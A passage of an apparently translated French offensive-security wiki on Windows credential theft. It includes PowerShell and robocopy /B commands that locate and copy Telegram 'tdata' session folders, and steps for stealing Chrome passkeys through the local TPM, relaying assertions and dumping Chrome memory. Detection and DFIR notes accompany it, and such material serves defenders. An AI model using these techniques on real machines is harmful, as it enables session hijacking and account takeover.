# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

Si les lectures ordinaires échouent et que le jeton du processus **contient déjà et active** `SeBackupPrivilege`, l’accès tenant compte des sauvegardes offre une solution de repli ; il n’obtient pas le privilège et n’élève pas les droits du processus. `CreateFileW` avec `FILE_FLAG_BACKUP_SEMANTICS` peut demander une sémantique de sauvegarde/restauration et contourner les contrôles de sécurité des fichiers lorsque les privilèges requis sont présents dans le jeton, mais cet indicateur seul ne permet pas de contourner un verrou de partage incompatible.<sup>[[10]](#references)[[11]](#references)</sup>

Pour les fichiers actifs verrouillés, créez/lisez une **copie fantôme de volume** ; pour les fichiers bloqués par les ACL, `robocopy /B` utilise le mode sauvegarde et contourne les ACL des fichiers et des répertoires.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Un implant soucieux de la bande passante peut d’abord envoyer uniquement l’inventaire des chemins de fichiers, recevoir un identifiant d’instantané ainsi que les chemins déjà stockés par le C2, puis ne téléverser que les fichiers manquants. Par conséquent, de petits transferts incrémentiels après l’énumération récursive de `tdata` peuvent tout de même correspondre à un vol de session réussi.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Détection et confinement

Corrélez l’accès récursif à `tdata` par un processus autre que Telegram avec l’activation de `SeBackupPrivilege`, l’ouverture de fichiers avec une sémantique de sauvegarde, une activité VSS ou un processus enfant `robocopy.exe` utilisant `/B`. Recherchez également l’énumération rapide de `%APPDATA%` et de `%LOCALAPPDATA%\Packages`, suivie de connexions sortantes provenant du même processus. Après une compromission, utilisez **Paramètres → Appareils** (ou **Confidentialité et sécurité → Sessions actives**) pour mettre fin aux sessions non reconnues ; activer la validation en deux étapes ne révoque pas à lui seul une autorisation déjà dérobée.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Vol d’identifiants de clés d’accès / WebAuthn depuis Chrome sous Windows

Si une exécution de code est obtenue sous le compte de l’**utilisateur victime** sur un hôte Windows utilisant **Chrome + les clés d’accès synchronisées du Gestionnaire de mots de passe Google**, les clés d’accès deviennent une cible intéressante après exploitation, même **sans privilèges d’administrateur/SYSTEM**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Artefacts locaux intéressants

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** stocke des enregistrements **`WebauthnCredentialSpecifics`** encodés en protobuf. Un processus exécuté par le même utilisateur peut énumérer l’**ID de partie utilisatrice (RP ID)**, le **nom d’utilisateur**, l’**ID d’identifiant** et les données de clé privée chiffrées des clés d’accès synchronisées.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** stocke l’état local d’inscription de l’appareil, notamment **`wrapped_identity_private_key`** et le secret enveloppé utilisé pour récupérer les identifiants synchronisés.<sup>[[4]](#references)</sup>

Triage rapide :

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>Les blobs de clés liées au TPM peuvent toujours être utilisés comme oracle de signature local

Si le navigateur exporte une clé d’identité adossée au TPM sous la forme **`NCRYPT_OPAQUE_KEY_BLOB`** et stocke ce blob dans un état accessible à l’utilisateur, le logiciel malveillant n’a **pas** besoin d’extraire la clé privée brute. Il peut simplement réimporter le blob sur la **même machine** et demander au TPM local de signer des données contrôlées par l’attaquant :<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Cela signifie que **la liaison matérielle empêche l’exportation vers un autre appareil, mais pas l’utilisation par le même utilisateur sur le terminal compromis**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Voies d’exploitation pratiques

1. **Relais de clé d’accès / d’identité de l’appareil**<sup>[[4]](#references)</sup>
   - Énumérer `WebauthnCredentialSpecifics` dans le LevelDB de Chrome.
   - Démarrer une connexion par clé d’accès et obtenir un nouveau défi WebAuthn.
   - Utiliser le blob `wrapped_identity_private_key` volé sur le TPM de la victime pour signer la liaison de la requête de l’authentificateur cloud.
   - Relayer l’assertion renvoyée au tiers de confiance.
   - C’est particulièrement utile lorsque le RP accepte `userVerification=preferred` ou ne rejette pas les assertions avec **`UV=0`**.
2. **Détournement d’une clé UV en attente**<sup>[[4]](#references)</sup>
   - Forcer une nouvelle configuration en supprimant `passkey_enclave_state` ou en envoyant une opération `device/forget` valide et signée.
   - Si la configuration laisse l’appareil à l’état **`uv_key_pending`**, enregistrer une clé publique UV contrôlée par l’attaquant.
   - Si le fournisseur ne vérifie pas l’attestation ni l’origine matérielle sécurisée de la nouvelle clé UV, les signatures ultérieures produites par la clé de l’attaquant sont considérées comme **`UV=1`**.
3. **Vol du secret maître / récupération du SDS**<sup>[[4]](#references)</sup>
   - Forcer une récupération ou une nouvelle association afin que Chrome récupère le secret maître des clés d’accès synchronisées.
   - Surveiller la recréation ou la modification de `passkey_enclave_state`, puis vider la mémoire de Chrome tant que le texte en clair du **secret du domaine de sécurité (SDS)** s’y trouve.
   - Utiliser le SDS récupéré pour déchiffrer les champs chiffrés de chaque enregistrement `WebauthnCredentialSpecifics` et récupérer les clés privées WebAuthn portables.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>Pistes d’analyse forensique numérique et de détection

- Surveiller la **suppression/recréation** de `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Déclencher une alerte en cas d’accès anormal à **`Sync Data\LevelDB`** de Chrome par des processus autres que le navigateur.
- Déclencher une alerte en cas de **vidage de la mémoire de Chrome** ou d’accès suspect à la mémoire entre processus.
- Rechercher des invites répétées de **code PIN de récupération du Gestionnaire de mots de passe Google** ou des reconfigurations inattendues.
- Gardez à l’esprit que le **`signCount`** WebAuthn est souvent inutile pour les clés d’accès synchronisées, car il peut rester constant ; la détection classique des clones est donc peu fiable.
## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Unit 42 – Enquête sur des années d’opérations passées inaperçues ciblant des secteurs de haute valeur](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo : hameçonnage par macro VBA Word via SMTP → déchiffrement des identifiants hMailServer → Veeam CVE-2023-27532 pour obtenir les privilèges SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Au cœur d’Ink Dragon : dévoiler le réseau de relais et le fonctionnement interne d’une opération offensive furtive](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Passer la clé d’accès : une nouvelle surface d’attaque dans l’authentification sans mot de passe](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / stockage des clés CNG](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Hacking Windows : Attaques contre les systèmes et réseaux Microsoft](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Comment fonctionne réellement le magasin de données Active Directory : au cœur de NTDS.dit (partie 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - Extraction à distance des mots de passe Lsass](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho élargit son arsenal de cyberespionnage avec la boîte à outils Still](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – Fonction CreateFileW et `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Mode de sauvegarde Robocopy `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [FAQ de Telegram – mettre fin aux sessions actives](https://telegram.org/faq)
- [14] [Microsoft Learn : Credential Guard à distance et administration restreinte](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn : protection et gestion des informations d’identification](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - entrées prises en charge et démarrage rapide](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB : Point de contrôle](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC et Covert : de nouveaux RAT propulsés par HTTP/3 ciblent les gouvernements d’Asie du Sud-Est](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
